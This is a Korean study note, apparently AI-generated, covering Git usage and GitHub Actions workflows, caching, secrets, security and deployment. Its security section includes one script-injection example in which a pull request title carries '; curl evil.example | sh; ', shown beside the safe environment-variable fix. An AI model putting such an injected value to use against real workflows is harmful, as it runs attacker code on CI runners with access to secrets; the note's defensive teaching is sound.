---
type: Entity
title: Git과 GitHub Actions
description: commit 하나가 배포가 되기까지, Git의 snapshot과 branch, merge와 rebase, 되돌리기부터 GitHub Actions의 workflow, 보안, 배포까지.
tags: [git, github-actions, ci-cd, devops]
status: draft
generated:
  by: claude-code/claude-opus-5-6
  at: "2026-12-24T00:00:00+09:00"
stale_after: "2027-06-24"
x-study-lesson: github-actions.lesson.json
sources:
  - id: gbranch
    resource: https://git-scm.com/book/en/v2/Git-Branching-Branches-in-a-Nutshell
    title: "Pro Git: Branches in a Nutshell"
  - id: prebase
    resource: https://git-scm.com/book/en/v2/Git-Branching-Rebasing
    title: "Pro Git: Rebasing"
  - id: grevert
    resource: https://git-scm.com/docs/git-revert
    title: "Git: git-revert"
  - id: ggc
    resource: https://git-scm.com/docs/git-gc
    title: "Git: git-gc"
  - id: gmerge
    resource: https://git-scm.com/docs/git-merge
    title: "Git: git-merge"
  - id: gignore
    resource: https://git-scm.com/docs/gitignore
    title: "Git: gitignore"
  - id: gbisect
    resource: https://git-scm.com/docs/git-bisect
    title: "Git: git-bisect"
  - id: githome
    resource: https://git-scm.com/
    title: "Git: 공식 사이트"
  - id: flow
    resource: https://docs.github.com/en/get-started/using-github/github-flow
    title: "GitHub Docs: GitHub flow"
  - id: prmerge
    resource: https://docs.github.com/en/pull-requests/reference/pull-request-merges
    title: "GitHub Docs: Pull request merges"
  - id: rules
    resource: https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets
    title: "GitHub Docs: About rulesets"
  - id: sensitive
    resource: https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/removing-sensitive-data-from-a-repository
    title: "GitHub Docs: Removing sensitive data from a repository"
  - id: pushprot
    resource: https://docs.github.com/en/code-security/concepts/secret-security/push-protection
    title: "GitHub Docs: Push protection"
  - id: syntax
    resource: https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax
    title: "GitHub Docs: Workflow syntax"
  - id: events
    resource: https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows
    title: "GitHub Docs: Events that trigger workflows"
  - id: runners
    resource: https://docs.github.com/en/actions/reference/runners/github-hosted-runners
    title: "GitHub Docs: GitHub-hosted runners"
  - id: cache
    resource: https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching
    title: "GitHub Docs: Dependency caching"
  - id: retention
    resource: https://docs.github.com/en/organizations/managing-organization-settings/configuring-the-retention-period-for-github-actions-artifacts-and-logs-in-your-organization
    title: "GitHub Docs: Actions retention period"
  - id: secrets
    resource: https://docs.github.com/en/actions/concepts/security/secrets
    title: "GitHub Docs: Secrets"
  - id: envs
    resource: https://docs.github.com/en/actions/reference/workflows-and-actions/deployments-and-environments
    title: "GitHub Docs: Deployments and environments"
  - id: token
    resource: https://docs.github.com/en/actions/concepts/security/github_token
    title: "GitHub Docs: GITHUB_TOKEN"
  - id: oidc
    resource: https://docs.github.com/en/actions/concepts/security/openid-connect
    title: "GitHub Docs: OpenID Connect"
  - id: reuse
    resource: https://docs.github.com/en/actions/how-tos/reuse-automations/reuse-workflows
    title: "GitHub Docs: Reuse workflows"
  - id: secure
    resource: https://docs.github.com/en/actions/reference/security/secure-use
    title: "GitHub Docs: Secure use reference"
  - id: prt
    resource: https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target
    title: "GitHub Docs: Securely using pull_request_target"
  - id: lock
    resource: https://docs.github.com/en/actions/concepts/security/workflow-dependency-lockfiles
    title: "GitHub Docs: Workflow dependency lockfiles"
  - id: debug
    resource: https://docs.github.com/en/actions/how-tos/monitor-workflows/enable-debug-logging
    title: "GitHub Docs: Enable debug logging"
  - id: limits
    resource: https://docs.github.com/en/actions/reference/limits
    title: "GitHub Docs: Actions limits"
  - id: billing
    resource: https://docs.github.com/en/billing/concepts/product-billing/github-actions
    title: "GitHub Docs: GitHub Actions billing"
  - id: rates
    resource: https://docs.github.com/en/billing/reference/actions-runner-pricing
    title: "GitHub Docs: Actions runner pricing"
  - id: checkout
    resource: https://github.com/actions/checkout
    title: "actions/checkout README"
  - id: cl-prt
    resource: https://github.blog/changelog/2026-12-02-github-actions-will-block-pull-request-target-by-default-in-affected-public-repo/
    title: "GitHub Changelog 2026-12-02: pull_request_target 기본 차단"
  - id: cl-lock
    resource: https://github.blog/changelog/2026-10-28-github-actions-workflow-lockfiles-are-generally-available/
    title: "GitHub Changelog 2026-10-28: workflow lockfiles GA"
  - id: cl-cache
    resource: https://github.blog/changelog/2026-06-26-read-only-actions-cache-for-untrusted-triggers/
    title: "GitHub Changelog 2026-06-26: read-only cache"
  - id: cl-par
    resource: https://github.blog/changelog/2026-06-25-actions-steps-can-now-be-run-in-parallel/
    title: "GitHub Changelog 2026-06-25: parallel steps"
  - id: cl-queue
    resource: https://github.blog/changelog/2026-05-07-github-actions-concurrency-groups-now-allow-larger-queues/
    title: "GitHub Changelog 2026-05-07: concurrency queue"
  - id: cl-node
    resource: https://github.blog/changelog/2026-09-23-node-20-is-no-longer-available-in-github-actions/
    title: "GitHub Changelog 2026-09-23: Node 20 제거"
---

# 한 줄 정의

Git은 프로젝트의 snapshot을 commit으로 쌓아 함께 고치는 버전 관리 도구이고, GitHub Actions는 그 commit이 push될 때 검사와 배포를 저절로 실행하는 CI/CD 도구다.

# 핵심 용어

- **Commit**: 프로젝트 전체의 snapshot에 부모, 작성자, 메시지를 붙인 것. 내용으로 계산한 hash가 이름이다.
- **Branch**: commit 하나를 가리키는, 옮길 수 있는 pointer.
- **HEAD**: 지금 작업 중인 branch나 commit을 가리키는 pointer.
- **Rebase**: 내 commit을 다른 commit 위에 새로 만드는 일. hash가 바뀐다.
- **Workflow**: event가 오면 실행되는 자동화. `.github/workflows/`의 YAML 파일 하나다.
- **Runner**: job을 실행하는 machine. GitHub-hosted는 job마다 새 VM이다.
- **OIDC(OpenID Connect)**: 오래가는 key 없이, job마다 짧게 쓰는 cloud token을 받는 방법.

# 외워둘 숫자

- reflog 보관: 기본 90일, 어디에서도 닿지 않는 기록은 30일[^ggc]
- job 최대 실행 시간: GitHub-hosted 6시간, self-hosted 5일[^limits]. `timeout-minutes` 기본값은 360분[^syntax]
- matrix: workflow 실행 하나에 job 256개까지[^limits]
- cache: 저장소마다 기본 10GB, 7일 동안 안 쓰면 삭제[^cache]
- artifact와 로그 보관: 기본 90일[^retention]
- `ubuntu-latest`(x64): 공개 저장소 4 CPU·16GB, 비공개는 2-core 요금 1분 $0.006[^runners][^rates]
- 확인한 버전: Git 2.98.0[^githome], `actions/checkout` v7.0.1 (2026년 12월)

# 전체 정리

## 시작하기: 첫 commit에서 첫 workflow까지

```bash
git config --global user.name "이름"
git config --global user.email "you@example.com"
git config --global init.defaultBranch main

git init shop && cd shop          # 새로 시작. 있는 저장소는 git clone <주소>
git add README.md
git commit -m "Add README"
git remote add origin git@github.com:example/shop.git
git push -u origin main           # -u는 다음부터 git push만 쳐도 되게 짝을 맞춘다
```

`.github/workflows/ci.yml`을 만들어 push하면 저장소의 **Actions** 탭에서 바로 돈다. commit 옆의 초록 체크나 빨간 X를 누르면 step마다 로그가 나온다. 여기까지 되면 `run`에 test 명령을 하나씩 더해 간다.

```yaml
name: ci
on: [push, pull_request]
permissions:
  contents: read
jobs:
  hello:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v7
      - run: ls -la
```

- email은 commit에 영원히 남고 공개된다. 회사 일과 개인 일을 나누려면 폴더별로 `includeIf` 설정을 쓴다. 공개하기 싫으면 GitHub의 `noreply` 주소를 쓴다.
- push 인증은 SSH key나 `gh auth login`으로 한다. 계정 비밀번호로는 안 된다.
- runner에는 처음에 내 코드가 없다. 그래서 거의 모든 job이 `actions/checkout`으로 시작한다.
- 처음부터 `main`에 push하지 말고 branch를 만들어 PR을 연다. 검사 결과를 보고 합치는 습관이 여기서 시작된다.
- YAML은 들여쓰기로 구조가 정해진다. push하기 전에 `actionlint`로 문법과 표현식을 검사하면 "고치고 push하고 기다리기"가 크게 준다. 이 레슨의 workflow도 actionlint 1.7.12로 검사했다.

## Git의 세 영역과 자주 쓰는 명령

파일은 세 곳을 거친다. **working tree**(지금 고치는 파일) → **staging area**(다음 commit에 넣을 것, index라고도 한다) → **repository**(commit된 것).

| 하려는 일 | 명령 |
|---|---|
| 상태 보기 | `git status` |
| 아직 안 올린 변경 / 올린 변경 보기 | `git diff` / `git diff --staged` |
| 파일의 일부만 staging | `git add -p` |
| branch 만들고 옮기기 | `git switch -c feature/coupon` |
| 파일의 변경 버리기 | `git restore price.py` |
| staging만 취소 | `git restore --staged price.py` |
| 잠깐 치워 두기 / 꺼내기 | `git stash -u` / `git stash pop` |
| 원격 소식만 받기 | `git fetch` |
| 받아서 내 commit을 그 위에 얹기 | `git pull --rebase` |
| 역사를 그림으로 | `git log --oneline --graph --all` |
| 이 줄을 누가 왜 고쳤나 | `git blame -w price.py` |
| 다른 branch의 commit 하나만 | `git cherry-pick 38007d8` |
| 두 branch를 폴더 두 개로 | `git worktree add ../hotfix main` |

`git pull`은 `fetch`한 뒤 합친다. 양쪽이 갈라졌는데 방법을 정해 두지 않았으면 `Need to specify how to reconcile divergent branches`로 멈춘다. `git config --global pull.rebase true`처럼 하나를 정해 둔다. 옛날 `checkout`은 branch 이동과 파일 되돌리기를 둘 다 해서 실수하기 쉬웠다. 지금은 `switch`와 `restore`로 나눠 쓴다.

**`git bisect`**는 버그가 들어온 commit을 이진 탐색으로 찾는다.[^gbisect] 확인하는 명령이 있으면 끝까지 저절로 간다.

```bash
git bisect start HEAD v1.2.0        # 나쁜 commit, 좋은 commit
git bisect run pytest tests/test_price.py
git bisect reset
```

commit 64개로 해 보니 확인 명령을 6번만 돌리고 41번째 commit을 찾았다. commit이 작을수록 찾은 뒤가 쉽다.

## 합치기와 conflict 해결

merge와 rebase의 차이는 단계에서 다뤘다. 둘 다 같은 곳을 서로 다르게 고쳤으면 **conflict**가 난다. 갈라진 뒤 상대 branch가 그대로였다면 merge commit 없이 pointer만 옮긴다. 이것이 **fast-forward**다.[^gmerge]

```text
$ git merge sale
Auto-merging price.py
CONFLICT (content): Merge conflict in price.py
Automatic merge failed; fix conflicts and then commit the result.
$ cat price.py
<<<<<<< HEAD
price = 9500
=======
price = 8000
>>>>>>> sale
```

1. `git status`로 `both modified`인 파일을 본다.
2. 표시 세 줄을 지우고 **옳은 내용**으로 고친다. 한쪽을 고르는 일이 아니라 두 의도를 합치는 일일 때가 많다.
3. test를 돌린다. conflict 없이 합쳐져도 동작이 깨질 수 있다.
4. `git add price.py` 뒤 `git merge --continue`. rebase 중이면 `git rebase --continue`다.
5. 자신이 없으면 `git merge --abort`로 처음으로 돌아간다.

`merge.conflictStyle`을 `zdiff3`로 바꾸면 갈라지기 전 원본도 보인다. 무엇을 무엇으로 바꾸려 했는지 알 수 있어 훨씬 쉽다.

```text
<<<<<<< HEAD
price = 8000
||||||| 841b407
price = 9000
=======
price = 9500
>>>>>>> origin/main
```

- rebase에서는 `ours`와 `theirs`가 뒤집힌다. `ours`가 상대(`main`), `theirs`가 내 commit이다.
- `package-lock.json` 같은 자동 생성 파일은 손으로 합치지 않는다. 한쪽을 고르고 다시 생성한다.
- 가장 좋은 방법은 branch를 짧게 유지하는 것이다. 며칠에 한 번이 아니라 매일 `main`을 가져온다.

## Branch 전략과 Pull Request

| 전략 | 방법 | 맞는 곳 |
|---|---|---|
| **GitHub flow** | `main` + 짧은 feature branch. PR로 합치고 바로 배포[^flow] | 대부분의 웹 서비스 |
| **Trunk-based** | 하루 안에 `main`에 합친다. 덜 된 기능은 feature flag로 숨긴다 | test 자동화가 잘 된 팀 |
| **Git flow** | `develop`, `release`, `hotfix` branch를 따로 둔다 | 여러 버전을 함께 지원하는 제품 |

환경마다 branch를 두는 방식(`dev`, `stg`, `prod`)은 branch끼리 내용이 어긋나기 쉽다. **같은 commit의 Image**를 환경만 바꿔 올리는 편이 안전하다.

PR을 합치는 방법은 세 가지다.[^prmerge]

| 방법 | `main`에 남는 것 | 되돌리기 |
|---|---|---|
| Merge commit | 모든 commit + merge commit | `git revert -m 1` |
| Squash and merge | PR 하나가 commit 하나 | `git revert` 한 번 |
| Rebase and merge | commit들이 한 줄로 | commit마다 |

PR 안의 commit이 "수정", "다시 수정"이라면 Squash가 깔끔하다. squash한 branch는 `main`에 있는 것과 hash가 달라서, 그 branch에서 계속 일하면 conflict가 난다. 합친 뒤에는 지우고 새로 딴다.

`main`은 **ruleset**이나 branch protection으로 지킨다. 직접 push 금지, 리뷰 1명 이상, required status check, force push 금지가 기본이다.[^rules] 도구가 막아 주면 사람이 서로 감시하지 않아도 된다.

## Commit 습관, .gitignore, secret을 올렸을 때

- commit 하나에 **한 가지 이유**만 담는다. 기능과 formatting을 섞으면 리뷰도 revert도 어렵다.
- 제목은 50자 안팎으로 무엇을, 본문에 **왜**를 쓴다. 무엇을 바꿨는지는 diff에 있다.
- `git add .` 전에 `git status`를 본다.

`.gitignore`는 **아직 추적하지 않는 파일**에만 듣는다.[^gignore] 이미 commit한 파일은 목록에 적어도 계속 추적된다.

```text
$ echo ".env" > .gitignore          (이미 commit한 뒤에 추가했다)
$ git status --short
 M .env                             ← 여전히 추적 중
$ git rm --cached .env              (파일은 두고 추적만 멈춘다)
$ git commit -m "Untrack env"
$ git show HEAD~2:.env
TOKEN=abc                           ← 옛 commit에는 그대로 있다
```

그래서 secret을 commit했다면 파일을 지우는 것으로 끝나지 않는다. 순서가 중요하다.[^sensitive]

1. **그 key를 바로 폐기하고 새로 발급한다.** push한 순간 이미 샜다고 본다.
2. 그동안 누가 썼는지 cloud나 서비스의 접근 로그를 확인한다.
3. 폐기했다면 역사까지 고칠 필요는 보통 없다. 개인정보처럼 폐기할 수 없는 것만 `git filter-repo`로 지우고 모두가 다시 clone한다. 그래도 fork나 남의 clone에는 남는다.
4. GitHub의 push protection을 켜고[^pushprot], `gitleaks` 같은 도구를 pre-commit hook에 건다.

## Workflow 문법과 재사용

아래는 test, build, deploy를 잇는 전체 예시다. actionlint를 통과했다.

```yaml
name: ci
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    strategy:
      fail-fast: false
      matrix:
        python: ["3.12", "3.13"]
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with:
          python-version: ${{ matrix.python }}
          cache: pip
      - run: pip install -r requirements.txt
      - run: pytest --junitxml=report.xml

  build:
    needs: test
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    permissions:
      contents: read
      packages: write
    steps:
      - uses: actions/checkout@v7
      - uses: docker/setup-buildx-action@v4
      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - uses: docker/build-push-action@v7
        with:
          push: true
          tags: ghcr.io/example/shop-api:${{ github.sha }}
          cache-from: type=gha
          cache-to: type=gha,mode=max

  deploy:
    needs: build
    runs-on: ubuntu-24.04
    environment: production
    steps:
      - uses: actions/checkout@v7
      - run: ./deploy.sh "$IMAGE"
        env:
          IMAGE: ghcr.io/example/shop-api:${{ github.sha }}
```

| `on`의 event | 언제 | 조심할 점 |
|---|---|---|
| `push` | commit이 올라올 때 | `GITHUB_TOKEN`으로 한 push는 새 실행을 만들지 않는다[^token] |
| `pull_request` | PR이 열리고 바뀔 때 | `main`과 합친 결과로 돈다. fork에는 secret이 없다[^events] |
| `workflow_dispatch` | 버튼이나 API로 직접 | 파일이 default branch에 있어야 한다 |
| `schedule` | cron | 기본은 UTC. `timezone: "Asia/Seoul"`을 쓸 수 있다. 정각에는 밀리거나 빠질 수 있다[^events] |

- `needs`한 job이 실패하면 뒤 job은 건너뛴다. 정리 작업처럼 꼭 해야 하면 `if: always()`를 쓴다.
- `timeout-minutes`를 늘 적는다. 기본은 6시간이라 멈춘 test가 요금을 계속 쓴다.
- 여러 step을 한 job 안에서 동시에 돌리려면 `parallel`이나 `background: true`를 쓴다(2026년 6월부터).[^cl-par]
- job 사이에 값 하나를 넘길 때는 `echo "tag=v1" >> "$GITHUB_OUTPUT"`과 job의 `outputs`를 쓴다.

같은 YAML을 저장소마다 복사하지 말고 **재사용**한다.

| | Reusable workflow | Composite action |
|---|---|---|
| 묶는 것 | job 전체 | step 여러 개 |
| 부르는 곳 | `jobs.<id>.uses` | `steps[].uses` |
| runner | 스스로 정한다 | 부른 job의 runner |
| secret | `secrets:`로 받는다 | input으로 넘겨야 한다 |
| 맞는 곳 | 회사 표준 CI, 배포 절차 | "설치하고 cache 잡기" 같은 묶음 |

```yaml
# .github/workflows/python-test.yml
on:
  workflow_call:
    inputs:
      python-version: { type: string, required: true }
jobs:
  test:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with: { python-version: "${{ inputs.python-version }}" }
      - run: pytest
```

```yaml
# 부르는 쪽
jobs:
  test:
    uses: ./.github/workflows/python-test.yml
    with: { python-version: "3.13" }
```

다른 저장소의 것은 `example/ci/.github/workflows/python-test.yml@<commit SHA>`로 부른다. 10단계까지 겹칠 수 있고, 안쪽으로 갈수록 권한은 줄일 수만 있다.[^reuse] `secrets: inherit`는 편하지만 모든 secret을 넘기므로 필요한 것만 적는 편이 낫다.

## Runner: 어디서 돌릴까

GitHub-hosted runner는 job마다 새 VM이고 끝나면 사라진다. GitHub-hosted와 self-hosted의 비교는 단계에서 다뤘다.

| label | 쓰는 곳 | 1분 요금[^rates] |
|---|---|---|
| `ubuntu-slim` | 1 CPU. label 붙이기, 알림 같은 가벼운 일 | $0.002 |
| `ubuntu-24.04`, `ubuntu-latest` | 대부분 | $0.006 |
| `ubuntu-24.04-arm` | arm64 Image build. QEMU보다 빠르다 | $0.005 |
| `windows-latest` | Windows 앱 | $0.010 |
| `macos-latest` | iOS, macOS 앱 | $0.062 |

요금은 비공개 저장소에만 붙는다. 공개 저장소에서 표준 runner는 무료다.

- `ubuntu-latest`는 어느 날 다음 버전으로 바뀐다. 2026년 12월에는 24.04를 가리키고 26.04도 고를 수 있다.[^runners] 갑자기 깨지는 것이 싫으면 `ubuntu-24.04`처럼 버전을 적고 직접 올린다.
- 표준 runner로 모자라면 larger runner가 있다. 유료이고 공개 저장소에서도 돈을 낸다.[^billing]
- self-hosted를 쓴다면 job마다 새로 만들고 버리는 **ephemeral runner**로 띄운다. Kubernetes에서는 Actions Runner Controller(ARC)가 그 일을 한다. 앞 job이 남긴 파일과 token을 다음 job이 읽는 사고를 막는다.
- job에서 DB가 필요하면 `services:`에 적는다. test 동안만 PostgreSQL Container를 띄워 준다. 준비될 때까지 기다리도록 health check option을 함께 적는다.

## Cache와 Artifact

둘 다 파일을 저장하지만 목적이 다르다.

| | Cache | Artifact |
|---|---|---|
| 목적 | 다음 실행을 빠르게 | 결과물을 남기거나 다음 job에 넘기기 |
| 없으면 | 느려질 뿐 되어야 한다 | 다음 단계가 실패한다 |
| 예 | npm, pip, Gradle 패키지 | test report, build 결과 |
| 보관 | 7일 동안 안 쓰면 삭제, 기본 10GB[^cache] | 기본 90일[^retention] |

`actions/setup-python`, `setup-node`, `setup-java`는 `cache:` 한 줄로 알아서 한다. 직접 할 때는 이렇게 쓴다.

```yaml
- uses: actions/cache@v6
  with:
    path: ~/.npm
    key: npm-${{ runner.os }}-${{ hashFiles('package-lock.json') }}
    restore-keys: npm-${{ runner.os }}-
```

`key`가 정확히 맞으면 그대로 쓴다. 안 맞으면 `restore-keys`로 시작하는 것 중 최근 것을 가져와 모자란 것만 받고, 끝날 때 새 key로 저장한다. 한 번 저장한 key의 내용은 바뀌지 않으므로 lockfile의 hash를 넣어야 갱신된다.

- PR은 자기 branch와 base branch의 cache만 볼 수 있다. 다른 PR의 cache는 못 본다. `main`에서도 workflow를 돌려 두면 모든 PR이 그 cache를 쓴다.
- cache에 token을 넣지 않는다. 읽기 권한이 있으면 PR로 꺼내 볼 수 있다.[^cache]
- test가 실패했을 때 report를 남기려면 `if: failure()`를 붙인다.

```yaml
- if: failure()
  uses: actions/upload-artifact@v7
  with:
    name: report-${{ matrix.python }}
    path: report.xml
    retention-days: 7
```

matrix job끼리 artifact 이름이 겹치면 실패하므로 이름에 matrix 값을 넣는다.

## Secret, variable, environment

| | 쓰는 법 | 로그에서 | 넣을 것 |
|---|---|---|---|
| secret | `${{ secrets.DB_URL }}` | `***`로 가려진다 | 비밀번호, API key |
| variable | `${{ vars.REGION }}` | 그대로 보인다 | 지역, 주소 |
| `env` | `$NAME` | 그대로 보인다 | 이 job에서만 쓰는 값 |

secret과 variable은 organization, repository, environment 단위로 둔다.

로그에서 가려 주는 기능은 **보장되지 않는다**. base64로 바꾸거나 JSON의 일부로 찍으면 그대로 나온다.[^secrets] JSON 덩어리를 secret 하나로 넣지 말고 값마다 나눈다. command line 인자로 넘기면 process 목록에 보이므로 환경 변수로 넘긴다.

```yaml
- run: ./migrate.sh
  env:
    DB_URL: ${{ secrets.DB_URL }}
```

**environment**는 `production`처럼 배포 대상에 붙이는 이름이다. job에 `environment: production`을 적으면 세 가지를 걸 수 있다.[^envs]

- **required reviewers**: 정한 사람이 승인해야 job이 시작한다.
- **branch 제한**: `main`에서만 배포할 수 있다.
- **environment secret**: 승인되기 전에는 job이 secret을 읽지 못한다.

Free, Pro, Team 요금제에서 required reviewers와 wait timer는 **공개 저장소에서만** 된다. Free는 environment secret도 비공개 저장소에서 못 쓴다.[^envs] 이때는 `workflow_dispatch`로 배포를 직접 눌러 시작하는 방법을 쓴다.

## 보안

1. **최소 권한**: workflow 맨 위에 `permissions: contents: read`를 적고, 필요한 job에서만 `packages: write`처럼 더한다. 하나라도 적으면 적지 않은 권한은 모두 없음이 된다.[^syntax]
2. **action 고정**: commit SHA로 고정하거나 lockfile(`.github/workflows/actions.lock`)을 쓴다. lockfile은 action이 안에서 부르는 action까지 고정하고, GitHub은 이것을 SHA보다 먼저 권한다.[^lock] 이 문서의 예시는 읽기 쉽게 tag로 적었다.
3. **`pull_request_target`을 피한다**: 단계에서 다뤘다. label 붙이기처럼 PR의 코드를 **실행하지 않는** 일에만 쓴다.[^prt] `workflow_run`과 `issue_comment`도 같은 위험이 있다.
4. **script injection**: PR 제목이나 branch 이름은 남이 정하는 값이다. `${{ }}`는 shell이 돌기 전에 글자를 그대로 끼워 넣는다.

```yaml
# 위험: 제목이  "; curl evil.example | sh; "  이면 그대로 실행된다
- run: echo "PR ${{ github.event.pull_request.title }}"

# 안전: 환경 변수로 넘기면 글자로만 다룬다
- run: echo "PR $TITLE"
  env:
    TITLE: ${{ github.event.pull_request.title }}
```

```text
$ actionlint
… "github.event.pull_request.title" is potentially untrusted. avoid using it
directly in inline scripts. instead, pass it through an environment variable. (줄인 예시)
```

5. **오래가는 key를 없앤다**: 아래의 OIDC를 쓴다.
6. **workflow 파일을 지킨다**: `CODEOWNERS`에 `.github/workflows/`를 넣어 정한 사람의 승인을 받게 한다.[^secure]
7. **갱신한다**: Dependabot에 `github-actions`를 넣어 갱신 PR을 받는다. 패키지 쪽은 [의존성 보안](../concepts/dependency-security.md)에서 이어진다.

## 배포: OIDC와 배포 방식

cloud에 배포하려면 자격 증명이 필요하다. access key를 secret에 넣으면 새어 나갔을 때 폐기하기 전까지 계속 쓰인다. **OIDC**는 GitHub이 "이 저장소의 이 branch에서 도는 job"이라는 서명된 token을 만들고, cloud가 그것을 확인해 그 job 동안만 쓰는 token을 준다.[^oidc]

```yaml
permissions:
  id-token: write
  contents: read
jobs:
  deploy:
    runs-on: ubuntu-24.04
    environment: production
    steps:
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::123456789012:role/deploy
          aws-region: ap-northeast-2
      - run: aws sts get-caller-identity
```

cloud 쪽 신뢰 조건에 저장소와 branch나 environment를 **반드시** 적는다. 빠뜨리면 다른 저장소의 workflow도 그 role을 쓸 수 있다.

| 배포 방식 | 방법 | 되돌리기 | 비용 |
|---|---|---|---|
| Recreate | 끄고 새로 켠다 | 옛 버전을 다시 켠다 | 끊김이 있다 |
| Rolling | 몇 대씩 바꾼다 | 다시 Rolling | 두 버전이 잠깐 함께 돈다 |
| Blue-Green | 새 환경을 다 띄우고 한 번에 바꾼다 | 바로 되돌린다 | 자원이 두 배 |
| Canary | 일부 사용자에게 먼저 | 비율을 0으로 | 지표를 볼 준비가 필요하다 |

- **test한 Image를 그대로 배포한다.** 배포할 때 다시 build하면 test한 것과 다른 것이 나갈 수 있다.
- 두 버전이 함께 도는 동안 DB schema는 양쪽에 맞아야 한다. [Flyway](flyway.md)에서 컬럼을 더하고, 옮기고, 지우는 순서를 나눈다.
- 서버가 Registry를 지켜보다 스스로 가져가는 방식을 **GitOps**(Argo CD, Flux)라고 한다. CI가 운영 서버의 권한을 갖지 않아도 된다.

## 실패 디버깅

```bash
gh run list --branch main --status failure
gh run view <run-id> --log-failed        # 실패한 step의 로그만
gh run rerun <run-id> --failed --debug   # 실패한 job만, debug 로그를 켜고
gh workflow run ci.yml --ref my-branch   # workflow_dispatch로 시작
```

| 증상 | 먼저 볼 것 |
|---|---|
| workflow가 아예 안 뜬다 | 파일 위치와 확장자, `on`의 branch와 path 조건, YAML 오류 |
| `schedule`이나 버튼이 안 보인다 | workflow 파일이 default branch에 있는지 |
| bot이 push했는데 안 돈다 | `GITHUB_TOKEN`으로 한 push인지. GitHub App token을 쓴다 |
| PR의 required check가 계속 Pending이다 | path나 branch filter로 workflow가 통째로 건너뛰어졌다. workflow는 늘 띄우고 job의 `if`로 건너뛴다[^syntax] |
| `Resource not accessible by integration` | `permissions`가 모자란다 |
| fork PR에서만 secret이 비어 있다 | 정상이다. secret이 필요 없는 test로 나눈다 |
| 내 컴퓨터에서는 되는데 runner에서 실패 | OS, 버전, 시간대(UTC), 파일 이름 대소문자, 실행 순서 |
| 가끔만 실패한다(flaky) | 시간과 순서에 기대는 test, port 충돌, 외부 API |

- 더 자세한 로그가 필요하면 repository variable이나 secret에 `ACTIONS_STEP_DEBUG=true`를 넣는다.[^debug]
- required check는 고치지 않고 다시 돌리기만 하면 결국 아무도 믿지 않는다. flaky test는 표시해서 빼 두고 고친다.
- workflow를 고치며 commit 스무 개를 쌓기 쉽다. `actionlint`로 먼저 거르고, 긴 shell은 script로 빼서 내 컴퓨터에서 돌려 본다.

## 요금과 한도

공개 저장소의 표준 runner와 self-hosted runner는 Actions 요금이 없다. 비공개 저장소는 요금제에 든 금액을 먼저 쓰고, 넘으면 낸다.[^billing]

| 요금제 | 한 달에 든 금액 | Linux 표준 runner로 치면 | artifact 저장 |
|---|---|---|---|
| Free | $12 | 2,000분 | 500MB |
| Pro, Team | $18 | 3,000분 | 1GB, 2GB |
| Enterprise Cloud | $300 | 50,000분 | 50GB |

**job마다 1분 단위로 올림**한다.[^rates] 10초짜리 job 여섯 개는 6분이다.

| 한도[^limits] | 값 |
|---|---|
| job 실행 시간 (GitHub-hosted) | 6시간 |
| workflow 실행 하나 (승인 대기 포함) | 35일 |
| matrix | 256 job |
| 다시 실행 | 50번 |
| environment 승인 대기 | 30일 |

줄이는 순서는 이렇다.

1. PR에 새 commit이 오면 옛 실행을 취소한다: `cancel-in-progress`.
2. `timeout-minutes`로 멈춘 job을 끊는다.
3. 의존성과 Docker Layer를 cache한다. [Docker](docker.md)의 `COPY` 순서가 여기서도 효과를 낸다.
4. 문서만 바뀐 PR은 무거운 test를 건너뛴다.
5. macOS runner는 Linux의 10배쯤이다. 꼭 필요한 job에만 쓴다.
6. artifact의 `retention-days`를 줄인다.

## 더 깊이

- **Git 내부 구조**: blob, tree, commit, packfile. [Pro Git](https://git-scm.com/book/en/v2/Git-Internals-Git-Objects)
- **Git hook**: commit이나 push 전에 script를 돌린다. [공식 문서](https://git-scm.com/docs/githooks)
- **commit 서명**: 정말 그 사람이 만든 commit인지 확인한다. [공식 문서](https://docs.github.com/en/authentication/managing-commit-signature-verification/about-commit-signature-verification)
- **Git LFS**: 큰 binary 파일을 따로 저장한다. [공식 문서](https://git-lfs.com/)
- **monorepo와 sparse checkout**: 큰 저장소의 일부만 받는다. [공식 문서](https://git-scm.com/docs/git-sparse-checkout)
- **merge queue**: 합치기 직전 상태로 한 번 더 test하고 차례로 합친다. [공식 문서](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/configuring-pull-request-merges/managing-a-merge-queue)
- **action 직접 만들기**: JavaScript, Docker, composite 세 가지. [공식 문서](https://docs.github.com/en/actions/tutorials/create-actions/create-a-composite-action)
- **artifact attestation**: 어느 workflow가 만든 결과물인지 서명으로 남긴다. [공식 문서](https://docs.github.com/en/actions/concepts/security/artifact-attestations)

# 면접 질문

## merge와 rebase의 차이는 무엇이고 언제 무엇을 쓰나요?

merge는 두 역사를 잇는 commit을 하나 만들고 있던 commit은 그대로 둔다. rebase는 내 commit을 상대 branch 끝에 다시 만들어 역사를 한 줄로 만든다. 그래서 hash가 바뀐다.

혼자 쓰는 feature branch를 최신으로 맞출 때는 rebase, 함께 쓰는 branch에 합칠 때는 merge나 PR의 Squash를 쓴다. 남이 받아 간 commit은 rebase하지 않는다.[^prebase]

## 운영에 나간 commit에 문제가 있으면 어떻게 하나요?

먼저 서비스를 살린다. 직전 commit SHA의 Image를 다시 배포하면 build 없이 끝난다. DB migration이 함께 나갔다면 옛 코드가 새 schema에서 도는지 확인한다.

